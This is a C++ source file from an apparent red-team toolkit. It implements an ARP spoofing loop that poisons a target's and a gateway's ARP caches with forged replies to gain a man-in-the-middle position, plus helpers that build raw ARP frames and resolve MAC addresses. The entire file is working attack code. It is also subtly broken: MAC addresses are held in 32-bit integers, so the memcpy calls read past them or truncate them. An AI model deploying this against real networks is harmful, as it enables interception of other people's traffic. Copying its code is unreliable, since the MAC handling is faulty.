#include "arp_spoof.h"
#include "utils.h"

#include <sys/socket.h>
#include <linux/if_ether.h>
#include <linux/if_packet.h>
#include <net/if.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <cstring>
#include <thread>
#include <chrono>

namespace redteam::mitm {

#pragma pack(push, 1)
struct EtherHeader {
    uint8_t dst[6];
    uint8_t src[6];
    uint16_t type;
};

struct ArpHeader {
    uint16_t htype;
    uint16_t ptype;
    uint8_t hlen;
    uint8_t plen;
    uint16_t oper;
    uint8_t sha[6];
    uint32_t spa;
    uint8_t tha[6];
    uint32_t tpa;
};
#pragma pack(pop)

void arp_spoof_loop(const MitmConfig& config, const std::atomic<bool>& stopped) {
    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
    if (sock < 0) return;

    struct ifreq ifr{};
    strncpy(ifr.ifr_name, config.interface.c_str(), IFNAMSIZ - 1);
    ioctl(sock, SIOCGIFINDEX, &ifr);
    int ifindex = ifr.ifr_ifindex;

    ioctl(sock, SIOCGIFHWADDR, &ifr);
    uint8_t attacker_mac[6];
    memcpy(attacker_mac, ifr.ifr_hwaddr.sa_data, 6);

    uint32_t target_ip = inet_addr(config.target_ip.c_str());
    uint32_t gateway_ip = inet_addr(config.gateway_ip.c_str());

    uint32_t target_mac = get_mac(config.target_ip, config.interface);
    uint32_t gateway_mac = get_mac(config.gateway_ip, config.interface);

    struct sockaddr_ll addr{};
    addr.sll_family = AF_PACKET;
    addr.sll_ifindex = ifindex;
    addr.sll_halen = 6;
    addr.sll_protocol = htons(ETH_P_ARP);

    while (!stopped.load()) {
        // Spoof target: tell target we are gateway
        send_arp_raw(sock, addr, attacker_mac, target_mac, gateway_ip, target_ip, 2);

        // Spoof gateway: tell gateway we are target
        send_arp_raw(sock, addr, attacker_mac, gateway_mac, target_ip, gateway_ip, 2);

        std::this_thread::sleep_for(std::chrono::seconds(2));
    }

    close(sock);
}

void send_arp_raw(int sock, const struct sockaddr_ll& addr,
                  const uint8_t* attacker_mac, uint32_t target_mac,
                  uint32_t sender_ip, uint32_t target_ip, uint16_t oper) {
    uint8_t packet[sizeof(EtherHeader) + sizeof(ArpHeader)];
    EtherHeader* eth = reinterpret_cast<EtherHeader*>(packet);
    ArpHeader* arp = reinterpret_cast<ArpHeader*>(packet + sizeof(EtherHeader));

    uint8_t target_mac_bytes[6];
    memcpy(target_mac_bytes, &target_mac, 6);

    memcpy(eth->dst, target_mac_bytes, 6);
    memcpy(eth->src, attacker_mac, 6);
    eth->type = htons(ETH_P_ARP);

    arp->htype = htons(1);
    arp->ptype = htons(ETH_P_IP);
    arp->hlen = 6;
    arp->plen = 4;
    arp->oper = htons(oper);
    memcpy(arp->sha, attacker_mac, 6);
    arp->spa = sender_ip;
    memcpy(arp->tha, target_mac_bytes, 6);
    arp->tpa = target_ip;

    sendto(sock, packet, sizeof(packet), 0,
           reinterpret_cast<const struct sockaddr*>(&addr), sizeof(addr));
}

uint32_t get_mac(const std::string& ip, const std::string& interface) {
    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
    if (sock < 0) return 0;

    struct ifreq ifr{};
    strncpy(ifr.ifr_name, interface.c_str(), IFNAMSIZ - 1);
    ioctl(sock, SIOCGIFINDEX, &ifr);
    int ifindex = ifr.ifr_ifindex;

    ioctl(sock, SIOCGIFHWADDR, &ifr);
    uint8_t attacker_mac[6];
    memcpy(attacker_mac, ifr.ifr_hwaddr.sa_data, 6);

    uint32_t target_ip = inet_addr(ip.c_str());

    struct sockaddr_ll addr{};
    addr.sll_family = AF_PACKET;
    addr.sll_ifindex = ifindex;
    addr.sll_halen = 6;
    addr.sll_protocol = htons(ETH_P_ARP);

    // Send ARP request
    uint8_t packet[sizeof(EtherHeader) + sizeof(ArpHeader)];
    EtherHeader* eth = reinterpret_cast<EtherHeader*>(packet);
    ArpHeader* arp = reinterpret_cast<ArpHeader*>(packet + sizeof(EtherHeader));

    uint8_t broadcast_mac[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    memcpy(eth->dst, broadcast_mac, 6);
    memcpy(eth->src, attacker_mac, 6);
    eth->type = htons(ETH_P_ARP);

    arp->htype = htons(1);
    arp->ptype = htons(ETH_P_IP);
    arp->hlen = 6;
    arp->plen = 4;
    arp->oper = htons(1);
    memcpy(arp->sha, attacker_mac, 6);
    arp->spa = get_local_ip(interface);
    memset(arp->tha, 0, 6);
    arp->tpa = target_ip;

    sendto(sock, packet, sizeof(packet), 0,
           reinterpret_cast<const struct sockaddr*>(&addr), sizeof(addr));

    // Wait for reply
    uint8_t buffer[1500];
    fd_set read_fds;
    FD_ZERO(&read_fds);
    FD_SET(sock, &read_fds);

    timeval tv;
    tv.tv_sec = 3;
    tv.tv_usec = 0;

    int sel = select(sock + 1, &read_fds, nullptr, nullptr, &tv);
    uint32_t mac = 0;

    if (sel > 0 && FD_ISSET(sock, &read_fds)) {
        ssize_t recv_len = recvfrom(sock, buffer, sizeof(buffer), 0, nullptr, nullptr);
        if (recv_len >= static_cast<ssize_t>(sizeof(EtherHeader) + sizeof(ArpHeader))) {
            EtherHeader* resp_eth = reinterpret_cast<EtherHeader*>(buffer);
            ArpHeader* resp_arp = reinterpret_cast<ArpHeader*>(buffer + sizeof(EtherHeader));

            if (ntohs(resp_eth->type) == ETH_P_ARP &&
                ntohs(resp_arp->oper) == 2 &&
                resp_arp->spa == target_ip) {
                memcpy(&mac, resp_arp->sha, 4);
            }
        }
    }

    close(sock);
    return mac;
}

void send_arp(const std::string& target_ip, uint32_t target_mac,
              const std::string& sender_ip, uint32_t sender_mac, bool is_request,
              const std::string& interface) {
    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
    if (sock < 0) return;

    struct ifreq ifr{};
    strncpy(ifr.ifr_name, interface.c_str(), IFNAMSIZ - 1);
    ioctl(sock, SIOCGIFINDEX, &ifr);
    int ifindex = ifr.ifr_ifindex;

    ioctl(sock, SIOCGIFHWADDR, &ifr);
    uint8_t attacker_mac[6];
    memcpy(attacker_mac, ifr.ifr_hwaddr.sa_data, 6);

    uint32_t target_ip_addr = inet_addr(target_ip.c_str());
    uint32_t sender_ip_addr = inet_addr(sender_ip.c_str());

    struct sockaddr_ll addr{};
    addr.sll_family = AF_PACKET;
    addr.sll_ifindex = ifindex;
    addr.sll_halen = 6;
    addr.sll_protocol = htons(ETH_P_ARP);

    send_arp_raw(sock, addr, attacker_mac, target_mac, sender_ip_addr, target_ip_addr,
                 is_request ? 1 : 2);

    close(sock);
}

} // namespace redteam::mitm